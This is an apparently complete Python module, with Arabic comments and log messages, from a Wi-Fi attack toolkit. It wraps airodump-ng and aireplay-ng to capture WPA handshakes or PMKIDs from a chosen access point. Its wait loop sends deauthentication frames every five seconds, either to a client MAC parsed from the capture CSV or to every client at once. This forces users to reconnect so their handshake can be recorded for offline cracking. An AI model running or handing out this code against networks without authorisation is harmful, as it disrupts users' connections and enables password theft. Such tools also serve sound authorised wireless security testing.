"""التقاط المصافحات عبر airodump-ng وaireplay-ng."""

from __future__ import annotations

import os
import signal
import subprocess
import time

from . import utils

POLL = 1.0


class CaptureSession:
    def __init__(self, iface, bssid, channel=None, outdir="captures",
                 deauth=True, deauth_count=5, timeout=120, pmkid=False):
        self.iface = iface
        self.bssid = bssid.upper()
        self.channel = channel
        self.outdir = outdir
        self.deauth = deauth
        self.deauth_count = deauth_count
        self.timeout = timeout
        self.pmkid = pmkid
        self.base = os.path.join(outdir, "hs-" + self.bssid.replace(":", ""))
        self.proc = None
        self.cap = None

    def _command(self):
        return ["airodump-ng", "-w", self.base, "-c", str(self.channel),
                "--bssid", self.bssid, "--output-format", "pcap", self.iface]

    def _clean(self):
        for suffix in ("-01.cap", "-01.csv", "-01.kismet.csv",
                       "-01.kismet.netxml", "-01.log.csv"):
            path = self.base + suffix
            if os.path.exists(path):
                try:
                    os.remove(path)
                except OSError:
                    pass

    def _client_mac(self):
        path = self.base + "-01.csv"
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as fh:
                lines = fh.read().splitlines()
        except FileNotFoundError:
            return None
        section = None
        for line in lines:
            low = line.lower()
            if low.startswith("station mac"):
                section = "client"
                continue
            if low.startswith("bssid"):
                section = "ap"
                continue
            if section == "client":
                parts = [p.strip() for p in line.split(",")]
                if len(parts) > 5 and parts[5].upper() == self.bssid:
                    return parts[0]
        return None

    def _has_handshake(self):
        path = self.base + "-01.cap"
        if not os.path.exists(path):
            return False
        from . import handshake as hs
        try:
            complete, pmkids, _ = hs.scan_capture(path)
        except Exception:
            return False
        if self.pmkid:
            return bool(pmkids)
        return bool(complete)

    def start(self):
        if not utils.have("airodump-ng"):
            raise RuntimeError("يلزم تثبيت aircrack-ng")
        os.makedirs(self.outdir, exist_ok=True)
        self._clean()
        self.proc = subprocess.Popen(
            self._command(),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        self.cap = self.base + "-01.cap"
        utils.info(f"التقاط على {self.iface} للهدف {self.bssid}")
        return self

    def _deauth(self, client):
        if not utils.have("aireplay-ng"):
            return
        target = client or "FF:FF:FF:FF:FF:FF"
        cmd = ["aireplay-ng", "-0", str(self.deauth_count), "-a", self.bssid,
               "-c", target, self.iface]
        utils.info(f"إرسال deauth إلى {target}")
        subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def wait(self):
        start = time.time()
        last_deauth = 0.0
        while time.time() - start < self.timeout:
            time.sleep(POLL)
            if self._has_handshake():
                elapsed = time.time() - start
                utils.ok(f"تم التقاط مصافحة في {elapsed:.1f} ثانية")
                return True
            if self.deauth and time.time() - last_deauth > 5:
                client = self._client_mac()
                self._deauth(client)
                last_deauth = time.time()
        return False

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.send_signal(signal.SIGINT)
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()

    def __enter__(self):
        return self.start()

    def __exit__(self, *exc):
        self.stop()
        return False


def capture(iface, bssid, channel=None, **kwargs):
    session = CaptureSession(iface, bssid, channel, **kwargs)
    try:
        session.start()
        ok = session.wait()
    finally:
        session.stop()
    return ok, session.cap
